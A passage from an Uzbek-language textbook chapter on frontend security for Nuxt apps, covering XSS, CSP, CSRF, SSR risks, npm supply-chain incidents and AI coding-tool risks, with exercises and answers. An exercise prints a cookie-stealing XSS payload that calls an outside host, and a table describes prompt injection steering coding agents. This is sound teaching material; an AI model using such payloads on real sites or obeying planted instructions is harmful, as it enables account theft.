---
num: 9
title: Frontend xavfsizligi: hujumlar va himoya usullari
short: Xavfsizlik
en: Frontend security
zone: coral
zonename: Xavfsizlik
roadmap: 3- va 14-haftalar · capstone
time: 8–10 soat
versions: OWASP Top 10:2025 · CSP Level 3 · Trusted Types · nuxt-security 2.7 · DOMPurify 3.5
lead: Oldingi boblarda har texnologiyaning o‘ziga xos xavflari ko‘rsatildi. Bu bob ularni bitta tizimga yig‘adi: frontendga qayerdan hujum qilinadi, har hujum qanday ishlaydi, qaysi himoya qatlami uni to‘xtatadi va Nuxt loyihasida bularning hammasi qanday sozlanadi. 2025–2026-yillarda eng ko‘p zarar keltirgan ikki yo‘nalish — server rendering zaifliklari va npm supply chain hujumlari — alohida ko‘riladi.
---

## Tahdid modeli: hujum qayerdan keladi

Xavfsizlik “bitta sozlama” emas, balki savollar ketma-ketligi: **nimani himoya qilamiz** (foydalanuvchi ma’lumoti, sessiya, pul, kod), **kimdan** (tashqi hujumchi, boshqa foydalanuvchi, zararli paket), **qaysi yo‘l bilan** va **qaysi qatlam to‘xtatadi**.

::: fig Frontend ilovaning hujum yuzasi: to‘rt zona va har birining asosiy hujumlari
<!--dg:sec_threat-->
:::

| OWASP Top 10:2025 | Frontend dasturchi uchun ma’nosi | Bob |
|---|---|---|
| A01 Broken Access Control | UI’da yashirilgan tugma — himoya emas; har endpoint ruxsatni tekshiradi; IDOR | 8, 9 |
| A02 Security Misconfiguration | CSP yo‘q, ochiq source map, production’da DevTools, noto‘g‘ri CORS | 1, 6, 9 |
| A03 Software Supply Chain Failures | Zararli npm paketlar, CI token’lari, lockfile | 7, 9 |
| A04 Cryptographic Failures | HTTP, token `localStorage` da, zaif sessiya kaliti | 1, 9 |
| A05 Injection | XSS (HTML/JS injection), template injection | 4, 9 |
| A06 Insecure Design | Avtorizatsiyani brauzerda “qilish”, token’ni JS’ga berish | 8 |
| A07 Authentication Failures | Rate limit yo‘q login, uzoq yashaydigan token, sessiya fixation | 9 |
| A08 Software or Data Integrity Failures | SRI’siz CDN skript, imzolanmagan yangilanish | 9 |
| A09 Security Logging & Alerting Failures | CSP buzilishlari va xatolar kuzatilmaydi | 9 |
| A10 Mishandling of Exceptional Conditions | Xato xabarida stack trace, `catch` da jim “davom etish” | 6 |

::: rule Asosiy qoida: chuqur himoya (defense in depth)
Hech bir chora 100% emas. XSS’ga qarshi: framework escaping + xavfli joylardan qochish + sanitizatsiya + CSP + Trusted Types + HttpOnly cookie. Bitta qatlam buzilsa, keyingisi zararni cheklaydi.
:::

## XSS: begona kodni sahifangizda bajarish

**Nima:** hujumchi o‘z JavaScript kodini sizning sahifangiz kontekstida bajartiradi. Bu kod foydalanuvchi nomidan istalgan so‘rov yuborishi, sahifadagi ma’lumotni o‘qishi, `localStorage` dagi token’ni o‘g‘irlashi, soxta login formasini ko‘rsatishi mumkin. Amalda XSS = foydalanuvchi hisobi ustidan nazorat.

| Turi | Qanday ishlaydi | Misol |
|---|---|---|
| **Stored** | Zararli kontent bazaga saqlanadi va boshqa foydalanuvchilarga ko‘rsatiladi | Vazifa izohida `<img src=x onerror=…>` + `v-html` |
| **Reflected** | URL parametri javobga aks etadi | `/search?q=<script>…` serverda escape’siz chiqarilsa |
| **DOM-based** | Brauzerdagi JS ishonchsiz manbani xavfli “sink” ga yozadi | `location.hash` → `innerHTML`; `?next=javascript:…` → `location.href` |

::: fig Stored XSS va uni to‘xtatadigan qatlamlar
<!--dg:sec_xss-->
:::

### Himoya qatlamlari

**1. Framework escaping.** Vue `{{ }}` va `:attr` ni avtomatik escape qiladi. Xavf faqat bu himoya chetlab o‘tiladigan joylarda: `v-html`, `innerHTML`, `:href` ga foydalanuvchi URL’i, `<component :is>`, runtime template kompilyatsiyasi (4-bob jadvali).

**2. Sanitizatsiya** — HTML ko‘rsatish haqiqatan kerak bo‘lsa (Markdown izohlar, rich text):

```ts [app/utils/render-markdown.ts]
import DOMPurify from 'isomorphic-dompurify'   // SSR’da ham ishlaydi (serverda jsdom ishlatadi)
import { marked } from 'marked'

export function renderMarkdown(md: string): string {
  const html = marked.parse(md, { async: false }) as string
  return DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true },          // SVG va MathML’siz — hujum yuzasi kichikroq
    FORBID_TAGS: ['style', 'form'],
    FORBID_ATTR: ['style'],
  })
}
// <div class="prose" v-html="renderMarkdown(comment.body)" />
```

::: tip Sanitizatsiyani qayerda qilish kerak
Eng ishonchli: **ko‘rsatishda** (chiqishda) — chunki bazadagi eski yoki boshqa yo‘l bilan kelgan ma’lumot ham tozalanadi. Serverda saqlashdan oldin tozalash — qo‘shimcha qatlam. DOMPurify’ni muntazam yangilang: mutation XSS (mXSS) bilan bog‘liq chetlab o‘tishlar vaqti-vaqti bilan topiladi va tuzatiladi.
:::

**Brauzerning o‘z sanitizeri:** `element.setHTML(untrusted)` — Sanitizer API. Standart sozlamada skriptlar va event handler atributlarini olib tashlaydi. Firefox 148 (2026-fevral) va Chrome/Edge 146 (2026-mart) qo‘llab-quvvatlaydi, Safari hali yo‘q — shuning uchun hozircha DOMPurify bilan birga, progressive enhancement sifatida:

```ts
if ('setHTML' in Element.prototype) el.setHTML(userHtml)
else el.innerHTML = DOMPurify.sanitize(userHtml)
```

**3. Content Security Policy (CSP)** — brauzerga qaysi manbadan skript, stil, rasm yuklash va qayerga so‘rov yuborish mumkinligini aytadigan header. To‘g‘ri sozlangan CSP XSS topilgan taqdirda ham inline va begona skriptlar bajarilishini to‘xtatadi.

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-3fd9c1a7e2' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self';
  connect-src 'self' https://api.app.uz;
  img-src 'self' data: https://cdn.app.uz;
  require-trusted-types-for 'script';
  report-to csp-endpoint
```

| Direktiva | Vazifasi |
|---|---|
| `script-src 'nonce-…' 'strict-dynamic'` | Faqat server har so‘rovda bergan nonce’li skriptlar va ular yuklagan skriptlar bajariladi. Inline `onerror=` va kiritilgan `<script>` — yo‘q |
| `object-src 'none'`, `base-uri 'none'` | Plaginlar va `<base>` orqali skript manzilini o‘zgartirishni taqiqlash |
| `frame-ancestors 'none'` | Sahifani boshqa saytda iframe ichida ochishni taqiqlash (clickjacking) |
| `connect-src` | `fetch`/WebSocket faqat ruxsat etilgan manzillarga — ma’lumotni tashqariga yuborishni qiyinlashtiradi |
| `require-trusted-types-for 'script'` | DOM sink’lariga oddiy string yozishni taqiqlash (keyingi bo‘lim) |
| `report-to` | Buzilishlar haqida hisobot — monitoring uchun |

::: warn CSP’ni birdaniga yoqmang
Avval `Content-Security-Policy-Report-Only` header bilan 1–2 hafta hisobotlarni yig‘ing: qaysi analytics, chat widget yoki shrift bloklanishini ko‘rasiz. Nonce faqat har so‘rovda HTML yaratiladigan joyda ishlaydi (SSR). Prerender qilingan sahifalarda — skript hash’lari (nuxt-security buni `ssg.hashScripts` bilan qiladi). `'unsafe-inline'` va `'unsafe-eval'` qo‘shish CSP foydasini deyarli yo‘qqa chiqaradi.
:::

**4. Trusted Types** — `innerHTML`, `outerHTML`, `document.write`, `script.src` kabi xavfli DOM sink’lariga **oddiy string** yozishni taqiqlaydi: faqat siz yaratgan “policy” orqali o‘tgan qiymat qabul qilinadi. Natijada kod bazasidagi barcha xavfli joylar bitta policy’ga yig‘iladi va audit qilinadi. 2026-yil fevralidan **Baseline** — barcha asosiy brauzerlarda mavjud.

```ts [app/plugins/trusted-types.client.ts]
import DOMPurify from 'dompurify'

export default defineNuxtPlugin(() => {
  if (!window.trustedTypes?.createPolicy) return
  // Yagona ruxsat etilgan yo‘l: har HTML DOMPurify’dan o‘tadi
  window.trustedTypes.createPolicy('default', {
    createHTML: (input) => DOMPurify.sanitize(input),
    createScriptURL: (url) => {
      const u = new URL(url, location.origin)
      if (u.origin === location.origin) return u.href
      throw new TypeError(`Ruxsat etilmagan skript manzili: ${u.origin}`)
    },
  })
})
```

::: tip Trusted Types’ni qanday joriy qilish
`Content-Security-Policy-Report-Only: require-trusted-types-for 'script'` bilan boshlang va hisobotlarga qarab kutubxonalar mosligini tekshiring. React 19.3 Trusted Types bilan ishlashni qo‘llab-quvvatlaydi; Vue va boshqa kutubxonalarda ichki `innerHTML` ishlatilishini report-only rejimda aniqlang.
:::

**5. HttpOnly cookie.** Sessiya cookie’si `HttpOnly` bo‘lsa, XSS uni o‘qiy olmaydi. Lekin XSS shu sahifadan foydalanuvchi nomidan so‘rov yubora oladi — shuning uchun bu “zararni cheklash”, oldini olish emas.

## CSRF: foydalanuvchi nomidan soxta so‘rov

**Nima:** foydalanuvchi `app.uz` ga login qilgan. U `evil.com` sahifasini ochadi, u yerdagi yashirin forma `app.uz/api/projects/p_1/delete` ga POST yuboradi. Brauzer cookie’ni avtomatik qo‘shsa — server so‘rovni foydalanuvchidan deb hisoblaydi.

::: fig CSRF hujumi va SameSite cookie’ning roli
<!--dg:sec_csrf-->
:::

| Himoya | Qanday ishlaydi | Izoh |
|---|---|---|
| `SameSite=Lax` (standart) yoki `Strict` | Boshqa saytdan kelgan POST/fetch’ga cookie qo‘shilmaydi | Asosiy himoya; `SameSite=None` faqat zarur bo‘lsa va `Secure` bilan |
| Holatni o‘zgartiruvchi amal — faqat POST/PUT/PATCH/DELETE | GET hech narsani o‘zgartirmaydi | `Lax` GET navigatsiyada cookie yuboradi |
| `Origin` / `Sec-Fetch-Site` tekshiruvi | Server so‘rov qaysi saytdan kelganini tekshiradi | Oddiy va samarali qo‘shimcha qatlam |
| CSRF token (synchronizer yoki double submit) | Sahifaga berilgan maxfiy token har so‘rovda qaytariladi | Eski brauzerlar yoki murakkab subdomen holatlari uchun |
| JSON API + maxsus header | Boshqa sayt `Content-Type: application/json` va maxsus headerni CORS ruxsatisiz yubora olmaydi | CORS to‘g‘ri sozlangan bo‘lishi shart |

```ts [server/middleware/csrf.ts]
// Holat o‘zgartiruvchi so‘rovlar faqat o‘z saytimizdan
export default defineEventHandler((event) => {
  if (['GET', 'HEAD', 'OPTIONS'].includes(event.method)) return
  const site = getHeader(event, 'sec-fetch-site')
  if (site) {
    if (site !== 'same-origin') throw createError({ statusCode: 403, statusMessage: 'Cross-site request' })
    return
  }
  // Sec-Fetch-Site yo‘q (eski klient) — Origin’ni tekshiramiz
  const origin = getHeader(event, 'origin')
  if (origin !== useRuntimeConfig(event).public.siteUrl) throw createError({ statusCode: 403 })
})
```

## Token va sessiyani qayerda saqlash

| Joy | XSS o‘g‘irlay oladimi | CSRF xavfi | Izoh |
|---|---|---|---|
| `localStorage` | **Ha** — har qanday skript o‘qiydi | Yo‘q | Eng ko‘p uchraydigan, lekin eng xavfli tanlov |
| `sessionStorage` | Ha | Yo‘q | Faqat tab yopilganda o‘chadi |
| JS xotirasida (o‘zgaruvchi) | Qiyinroq, lekin XSS so‘rov yubora oladi | Yo‘q | Sahifa yangilanganda yo‘qoladi → refresh token cookie’da |
| `HttpOnly; Secure; SameSite` cookie | **Yo‘q** | Bor → SameSite + Origin tekshiruvi | Veb ilovalar uchun tavsiya |
| **BFF** (token serverda, brauzerda faqat sessiya cookie) | Yo‘q | SameSite bilan himoyalangan | Eng xavfsiz; Nuxt’da tabiiy (6-bob) |

```http
Set-Cookie: __Host-session=eyJ…; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=604800
```

`__Host-` prefiksi brauzerni cookie faqat `Secure`, `Path=/` va `Domain`siz bo‘lishini talab qilishga majbur qiladi — subdomen orqali cookie’ni almashtirish (cookie tossing) mumkin bo‘lmaydi.

::: sec OAuth va SPA
Brauzer ilovalari uchun **Authorization Code + PKCE** oqimi ishlatiladi; eski Implicit flow (token URL’da qaytadi) tavsiya etilmaydi. Eng yaxshi variant — OAuth almashinuvini BFF’da qilish: token brauzerga umuman kelmaydi. Token’larni hech qachon URL’ga (`?token=…`) qo‘ymang — ular log, tarix va `Referer` orqali sizib chiqadi.
:::

## Boshqa brauzer tomonidagi hujumlar

| Hujum | Qanday ishlaydi | Himoya |
|---|---|---|
| **Clickjacking** | Saytingiz shaffof iframe’da ochiladi, foydalanuvchi bilmasdan tugmani bosadi | `frame-ancestors 'none'` (yoki `X-Frame-Options: DENY`) |
| **Open redirect** | `/login?next=https://evil.com` — login’dan keyin fishing saytiga | Faqat nisbiy yo‘llar yoki allowlist |
| **postMessage** | Har qanday oyna sizning oynangizga xabar yuboradi | `event.origin` ni tekshirish, `targetOrigin` ni aniq ko‘rsatish |
| **Prototype pollution** | `{"__proto__": {"isAdmin": true}}` chuqur merge orqali barcha obyektlarga tushadi | Zod bilan validatsiya, `structuredClone`, `Object.create(null)`, xavfsiz merge |
| **Uchinchi tomon skriptlari** (Magecart) | Analytics yoki chat widget buzilsa, to‘lov formasidan ma’lumot o‘g‘irlanadi | SRI (`integrity`), CSP, kam skript, to‘lov sahifasida — hech qanday tashqi skript |
| **CORS xatosi** | Server har qanday `Origin` ni `credentials: true` bilan qaytaradi | Aniq allowlist; `*` va credentials — birga emas |
| **Maxfiy ma’lumot mijozda** | `localStorage` da shaxsiy ma’lumot, `console.log(user)`, ochiq source map | Minimal ma’lumot, log tozalash, `sourcemap: 'hidden'` |

```ts [app/utils/safe-redirect.ts]
// Faqat o‘z saytimiz ichidagi nisbiy yo‘l: "/app/tasks" ✓, "//evil.com" ✕, "https://evil.com" ✕, "/\\evil.com" ✕
export function safeRedirect(target: unknown, fallback = '/app'): string {
  if (typeof target !== 'string') return fallback
  if (!target.startsWith('/') || target.startsWith('//') || target.startsWith('/\\')) return fallback
  return target
}
// await navigateTo(safeRedirect(route.query.next))
```

```ts
// postMessage: faqat kutilgan origin’dan va kutilgan shakldagi xabar
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://pay.provider.uz') return
  const msg = PaymentMessage.safeParse(event.data)       // Zod sxema
  if (!msg.success) return
  handlePayment(msg.data)
})
iframe.contentWindow?.postMessage({ type: 'init' }, 'https://pay.provider.uz')   // '*' emas
```

## SSR va server tomonidagi xavflar

Server rendering frontend kodini serverda ishlatadi — demak server zaifliklari ham frontend dasturchining mas’uliyatiga kiradi.

| Xavf | Qanday yuzaga keladi | Himoya |
|---|---|---|
| **SSRF** | Server route foydalanuvchi bergan URL’ga so‘rov yuboradi → ichki tarmoq, bulut metadata (`169.254.169.254`) | Domenlar allowlist’i, ichki IP’larni bloklash, redirect’larni kuzatmaslik |
| **Payload orqali sizish** | `useFetch` to‘liq user obyektini oladi → `__NUXT_DATA__` da parol hash’i, email | `pick`/`transform`, server DTO |
| **Shaxsiy sahifani keshlash** | CDN yoki `swr` shaxsiy sahifani boshqa foydalanuvchiga beradi | `Cache-Control: private, no-store`; shaxsiy route’larga `swr`/`isr` yo‘q |
| **So‘rovlararo holat aralashuvi** | Modul darajasidagi `ref` (6-bob) | `useState`, Pinia |
| **Framework zaifliklari** | Server komponentlari, islands, middleware’dagi xatolar | Tez yangilash, advisory’larga obuna |
| **Xato tafsilotlari** | Stack trace va SQL xatosi foydalanuvchiga ko‘rinadi | Production’da umumiy xabar, tafsilot — log’da |

::: sec 2025–2026: server rendering bilan bog‘liq jiddiy CVE’lar
- **React2Shell (CVE-2025-55182, 2025-yil 3-dekabr, CVSS 10.0)** — React Server Components protokolidagi deserializatsiya xatosi autentifikatsiyasiz masofadan kod bajarishga olib kelgan. Next.js App Router va boshqa RSC framework’lari ta’sirlangan; tuzatish: React 19.0.1 / 19.1.2 / 19.2.1 va tegishli Next.js patch’lari. 11-dekabrda shu sohada DoS va manba kodi ochilishi bo‘yicha qo‘shimcha advisory’lar chiqdi.
- **Next.js middleware bypass (CVE-2025-29927, 2025-mart)** — ichki `x-middleware-subrequest` headerini yuborish orqali middleware’dagi avtorizatsiyani chetlab o‘tish mumkin bo‘lgan.
- **Nuxt (2026)** — island endpoint’lari orqali middleware’ni chetlab o‘tish, server island props orqali kod bajarish, keshlangan payload’ning boshqa foydalanuvchiga ochilishi (jadval — 6-bobda).

Umumiy saboq: **avtorizatsiyani faqat middleware yoki route qoidalariga ishonib qoldirmang** — ma’lumot qaytaradigan har handler o‘zi tekshiradi; framework’ni kunlar ichida yangilay oladigan jarayon bo‘lsin.
:::

```ts [server/api/preview.get.ts]
// SSRF himoyasi: faqat ruxsat etilgan domenlar, faqat https, redirect’siz
const ALLOWED = new Set(['images.app.uz', 'cdn.app.uz'])

export default defineEventHandler(async (event) => {
  const { url } = await getValidatedQuery(event, z.object({ url: z.string().url() }).parse)
  const u = new URL(url)
  if (u.protocol !== 'https:' || !ALLOWED.has(u.hostname)) {
    throw createError({ statusCode: 400, statusMessage: 'URL ruxsat etilmagan' })
  }
  return $fetch.raw(u.href, { redirect: 'manual', timeout: 5000 })
})
```

## Supply chain: 2025–2026 xronologiyasi

npm paketi o‘rnatilganda uning `preinstall`/`postinstall` skriptlari dasturchi kompyuteri yoki CI runner’ida **sizning huquqlaringiz bilan** ishlaydi. Hujumchilar shundan foydalanib, maintainer akkauntlari va CI pipeline’larini egallab, mashhur paketlarning zararli versiyalarini chiqarishdi.

::: fig “Worm” sikli va uni uzadigan himoya nuqtalari
<!--dg:sec_supply-->
:::

| Sana | Hodisa | Hujum yo‘li | Nimani o‘g‘irlagan |
|---|---|---|---|
| 2025-sentyabr | `chalk`, `debug` va boshqa mashhur paketlar | Maintainer’ga fishing xati | Brauzerda kripto hamyon manzillarini almashtirish |
| 2025-sentyabr | Shai-Hulud — birinchi o‘z-o‘zidan tarqaluvchi npm worm | O‘g‘irlangan token bilan qurbonning boshqa paketlarini zararlash | npm/GitHub token’lari, bulut kalitlari |
| 2025-noyabr | Shai-Hulud 2.0 | `preinstall` skript; yuzlab paketlar | Token’lar, maxfiy ma’lumotlar ommaviy GitHub repo’larga |
| 2026-mart | Axios | O‘g‘irlangan token orqali qayta publish | npm token’lari, GitHub PAT |
| 2026-aprel | `@bitwarden/cli`, SAP CAP paketlari | `preinstall` skript (Bun asosidagi stealer) | Token’lar, bulut kalitlari, **Claude va MCP konfiguratsiya fayllari** |
| 2026-may | TanStack (373 versiya, 169 paket) va `@antv` (639 versiya, 323 paket) | GitHub Actions “pwn request”, kesh zaharlanishi, OIDC token’ni runner xotirasidan olish; maintainer akkaunti | CI/CD sirlari, parol menejerlari, bulut kalitlari |
| 2026-iyun | `@redhat-cloud-services` (32+ paket) | Xodimning GitHub akkaunti; **haqiqiy SLSA provenance** bilan | GitHub/npm/SSH, bulut, CI sirlari |
| 2026-iyul | AsyncAPI paketlari | Himoyalanmagan release branch → release workflow token’lari | RAT; bitta kompyuter AI assistent loyiha bog‘liqliklarini yuklaganda zararlangan |

::: rule Xulosalar
1) **Provenance zarur, lekin yetarli emas** — buzilgan pipeline ham “haqiqiy” imzo beradi. 2) Zararli versiyalar odatda bir necha soat ichida aniqlanadi — **kechiktirish** (`minimumReleaseAge` 1–3 kun) eng arzon va samarali himoya. 3) **Install skriptlarini o‘chirish** zararli kodning ishga tushishini to‘xtatadi. 4) Dasturchi kompyuteri — nishon: undagi token’lar, SSH kalitlari va AI agent konfiguratsiyalari ham himoyalanishi kerak.
:::

| Himoya (7-bobdagi sozlamalar bilan) | Kim uchun |
|---|---|
| Lockfile + `--frozen-lockfile` / `npm ci`; lockfile diff’ini review qilish | Har loyiha |
| `minimumReleaseAge` (pnpm 12 standart — 1 kun; tavsiya 3 kun) | Har loyiha |
| Install skriptlari o‘chiq, faqat `allowBuilds` ro‘yxati | Har loyiha |
| npm’ga publish — faqat trusted publishing (OIDC), 2FA | Paket chiqaruvchilar |
| CI: `pull_request_target` dan ehtiyot bo‘lish, minimal `permissions`, release branch himoyasi, egress filtrlash | CI egalari |
| Private registry proxy, ichki scope’lar faqat ichki registry’dan | Jamoalar |
| SBOM (`@cyclonedx/cyclonedx-npm`), Dependabot/Renovate, Socket yoki OSV-Scanner | Jamoalar |
| Hodisa bo‘lsa: barcha token va kalitlarni almashtirish, shu jumladan AI vositalar konfiguratsiyasidagilarni | Hamma |

## AI coding vositalari: yangi hujum yuzasi

AI assistentlar va agentlar kod yozadi, buyruq bajaradi, paket o‘rnatadi — demak ular ham hujum yo‘li bo‘lishi mumkin.

| Xavf | Misol | Himoya |
|---|---|---|
| **Agent konfiguratsiyasi — nishon** | 2026 stealer’lari `~/.claude.json`, MCP sozlamalarini o‘g‘irlagan: ularda API kalitlar va token’lar bo‘ladi | Kalitlarni konfiguratsiya fayllarida emas, secret manager’da; hodisadan keyin almashtirish |
| **Prompt injection** | README, issue yoki kod izohidagi yashirin ko‘rsatma agentni buyruq bajarishga yoki paket qo‘shishga undaydi | Buyruq va o‘rnatish uchun tasdiqlash; ishonchsiz repo’da avtomatik rejimni o‘chirish |
| **Slopsquatting** | AI mavjud bo‘lmagan paket nomini taklif qiladi, hujumchi o‘sha nom bilan zararli paket chiqaradi | Har yangi bog‘liqlikni qo‘lda tekshirish: npm sahifasi, yoshi, yuklashlar, repo |
| **Xavfli kod generatsiyasi** | `v-html`, server handler’da ruxsat tekshiruvi yo‘q, maxfiy kalit frontendda | Code review, ESLint qoidalari, xavfsizlik testlari |
| **Repo’dagi agent fayllari** | Zararli PR `.claude/`, `.vscode/`, `.github/` fayllarini o‘zgartiradi | Bu fayllarni ham code review’dan o‘tkazish, CODEOWNERS |

## Security headerlar va Nuxt konfiguratsiyasi

| Header | Tavsiya qiymat | Nimadan himoya |
|---|---|---|
| `Content-Security-Policy` | nonce + `strict-dynamic` (yuqorida) | XSS, ma’lumot sizishi |
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | HTTPS’dan HTTP’ga tushirish (MITM) |
| `X-Content-Type-Options` | `nosniff` | MIME sniffing orqali skript bajarish |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | URL’dagi ma’lumot sizishi |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Keraksiz brauzer API’laridan foydalanish |
| `frame-ancestors` / `X-Frame-Options` | `'none'` / `DENY` | Clickjacking |
| `Cross-Origin-Opener-Policy` | `same-origin` | Boshqa oyna orqali hujumlar (XS-Leaks) |
| `Cross-Origin-Resource-Policy` | `same-origin` (API, shaxsiy fayllar) | Boshqa saytlar resursingizni yuklashi |
| `Cache-Control` (shaxsiy sahifa/API) | `private, no-store` | Umumiy keshda sizish |

```ts [nuxt.config.ts]
export default defineNuxtConfig({
  modules: ['nuxt-security'],
  security: {
    nonce: true,                       // har SSR javobida yangi nonce
    sri: true,                         // build fayllariga integrity atributi
    headers: {
      contentSecurityPolicy: {
        'default-src': ["'self'"],
        'script-src': ["'self'", "'strict-dynamic'", "'nonce-{{nonce}}'"],
        'connect-src': ["'self'", 'https://api.app.uz'],
        'img-src': ["'self'", 'data:', 'https://cdn.app.uz'],
        'object-src': ["'none'"],
        'base-uri': ["'none'"],
        'frame-ancestors': ["'none'"],
        'form-action': ["'self'"],
      },
      strictTransportSecurity: { maxAge: 63072000, includeSubdomains: true, preload: true },
      xFrameOptions: 'DENY',
      referrerPolicy: 'strict-origin-when-cross-origin',
      permissionsPolicy: { camera: [], microphone: [], geolocation: [] },
    },
    rateLimiter: { tokensPerInterval: 100, interval: 60_000 },   // standart: 150 / 5 daqiqa
    requestSizeLimiter: { maxRequestSizeInBytes: 1_000_000 },
  },
  routeRules: {
    '/app/**': { headers: { 'cache-control': 'private, no-store' } },
    '/api/auth/login': { security: { rateLimiter: { tokensPerInterval: 5, interval: 60_000 } } },
  },
})
```

::: tip nuxt-security standartlari
Modul o‘rnatilishi bilan CSP (nonce, `strict-dynamic`), HSTS, `X-Frame-Options: SAMEORIGIN`, rate limiter (5 daqiqada 150 so‘rov), so‘rov hajmi cheklovi va CORS handler yoqiladi; CSRF himoyasi standart holatda **o‘chiq** (`csrf: false`). Standart `script-src` dagi `'unsafe-inline'` faqat eski brauzerlar uchun: nonce yoki `strict-dynamic` qo‘llab-quvvatlanadigan brauzerlar uni e’tiborsiz qoldiradi. Natijani `securityheaders.com` yoki Mozilla Observatory bilan tekshiring.
:::

## Zaifliklarni kuzatish jarayoni

1. **Obuna:** `nuxt/nuxt`, `vuejs/core` va asosiy bog‘liqliklar uchun GitHub Security Advisories; Dependabot alerts yoqilgan.
2. **Avtomatik tekshiruv:** CI’da `pnpm audit --prod` yoki OSV-Scanner; har reliz uchun SBOM.
3. **Muddatlar:** critical — 24–72 soat ichida yangilash, high — bir hafta ichida, qolganlari — rejali yangilanish bilan.
4. **Monitoring:** CSP `report-to` hisobotlari, xato monitoringi (Sentry va o‘xshashlar), login urinishlari.
5. **Hodisa rejasi:** kim qaror qiladi, qaysi kalitlar almashtiriladi, foydalanuvchilarga qanday xabar beriladi — oldindan yozilgan bo‘lsin.

## Tekshiruv ro‘yxati

| Soha | Tekshiruv |
|---|---|
| XSS | `v-html` faqat sanitizatsiya bilan; foydalanuvchi URL’lari `safeUrl` orqali; ESLint `vue/no-v-html` |
| CSP | nonce + `strict-dynamic`, `object-src 'none'`, `frame-ancestors`; report-only bilan sinalgan |
| Sessiya | `__Host-` + `HttpOnly; Secure; SameSite=Lax`; token `localStorage` da emas |
| CSRF | SameSite + `Sec-Fetch-Site`/`Origin` tekshiruvi; GET holatni o‘zgartirmaydi |
| Avtorizatsiya | Har server handler sessiya va resursga ruxsatni tekshiradi |
| Ma’lumot | Payload’da faqat kerakli maydonlar; `runtimeConfig.public` da sir yo‘q; source map yashirin |
| Kesh | Shaxsiy sahifa va API — `private, no-store` |
| Redirect | `safeRedirect`; `external: true` faqat allowlist bilan |
| Supply chain | Lockfile, `minimumReleaseAge`, install skriptlari o‘chiq, audit CI’da |
| Yangilash | Nuxt/Vue advisory’lariga obuna; critical — 72 soat ichida |
| AI vositalar | Agent buyruqlari tasdiq bilan; yangi paket qo‘lda tekshiriladi; agent fayllari review’da |

## Yangiliklar (2025–2026)

::: new Xavfsizlik sohasidagi muhim o‘zgarishlar
- **OWASP Top 10:2025** — “Software Supply Chain Failures” A03 o‘ringa ko‘tarildi; yangi A10 — “Mishandling of Exceptional Conditions”.
- **Trusted Types — Baseline** (2026-fevral): barcha asosiy brauzerlarda.
- **Sanitizer API (`setHTML`)** — Firefox 148 (2026-fevral), Chrome/Edge 146 (2026-mart); Safari’da hali yo‘q.
- **npm 12** (2026-iyul): dependency install skriptlari, git va URL bog‘liqliklari standart holatda o‘chiq; npm klassik token’lari 2025-dekabrda bekor qilingan.
- **pnpm 11–12**: `minimumReleaseAge` standart holatda yoqilgan; `allowBuilds`, `trustPolicy`.
- **React 19.3**: Trusted Types qo‘llab-quvvatlash. **Nuxt 4.6**: `useSession` — shifrlangan cookie sessiya va `runtimeConfig.appSecret`.
- **AI agent konfiguratsiyalari** stealer’larning doimiy nishoniga aylandi (2026-aprel va keyin).
:::

## Mashqlar

:::: ex oson | Hujum turini aniqlang
Qaysi hujum turi: 1) izohda `<img src=x onerror=fetch('//e.com?c='+document.cookie)>`; 2) `evil.com` dagi yashirin forma `app.uz/api/tasks/1` ga DELETE yuboradi; 3) saytingiz shaffof iframe ichida ochilib, “O‘chirish” tugmasi ustiga “Sovg‘a olish” yozuvi qo‘yilgan; 4) `/login?next=https://app-uz.com`.
::: ans
1) Stored XSS. 2) CSRF. 3) Clickjacking. 4) Open redirect (fishing uchun).
:::
::::

:::: ex oson | Token qayerda
Jamoa JWT’ni `localStorage` da saqlaydi va har so‘rovga `Authorization` header qo‘shadi. Asosiy xavf nima va qanday arxitekturaga o‘tishni tavsiya qilasiz?
::: ans
Har qanday XSS (shu jumladan zararli npm paket yoki uchinchi tomon skripti) token’ni o‘qib, uni tashqariga yuboradi — hujumchi foydalanuvchi sifatida sahifa yopilgandan keyin ham ishlaydi. Tavsiya: BFF — Nuxt server token’ni saqlaydi, brauzerda faqat `__Host-session` (`HttpOnly; Secure; SameSite=Lax`) cookie; CSRF uchun `Sec-Fetch-Site`/`Origin` tekshiruvi.
:::
::::

:::: ex o‘rta | Xavfsiz Markdown
Vazifa izohlari Markdown’da yoziladi va `v-html` bilan ko‘rsatiladi. SSR ham ishlatiladi. Xavfsiz render funksiyasini yozing va qaysi teglar/atributlar taqiqlanishini asoslang.
::: ans
`isomorphic-dompurify` (SSR’da ham ishlaydi) + `marked`: `DOMPurify.sanitize(marked.parse(md, { async: false }), { USE_PROFILES: { html: true }, FORBID_TAGS: ['style', 'form'], FORBID_ATTR: ['style'] })`. `style` — CSS orqali UI’ni soxtalashtirish va ma’lumot sizdirish; `form` — soxta login formalari; SVG/MathML profillari o‘chiq — mXSS yuzasini kamaytiradi. Havolalarga `rel="noopener noreferrer"` qo‘shish uchun DOMPurify hook’i.
:::
::::

:::: ex o‘rta | CSP’ni tahlil qiling
`Content-Security-Policy: script-src 'self' 'unsafe-inline' https:; object-src *` — bu siyosatning muammolarini toping va tuzatilgan variantini yozing.
::: ans
`'unsafe-inline'` — inline skript va `onerror=` ishlaydi, XSS himoyasi yo‘q; `https:` — istalgan HTTPS saytdan skript; `object-src *` — plagin orqali skript; `base-uri`, `frame-ancestors` yo‘q. Tuzatilgan: `default-src 'self'; script-src 'nonce-{random}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'` — avval Report-Only rejimda.
:::
::::

:::: ex o‘rta | CSRF middleware
Nitro uchun middleware yozing: holat o‘zgartiruvchi so‘rovlarda `Sec-Fetch-Site` faqat `same-origin` bo‘lsin, header bo‘lmasa `Origin` sayt manziliga teng bo‘lsin. Webhook endpoint’i (`/api/webhooks/*`) bundan istisno — nega va u qanday himoyalanadi?
::: ans
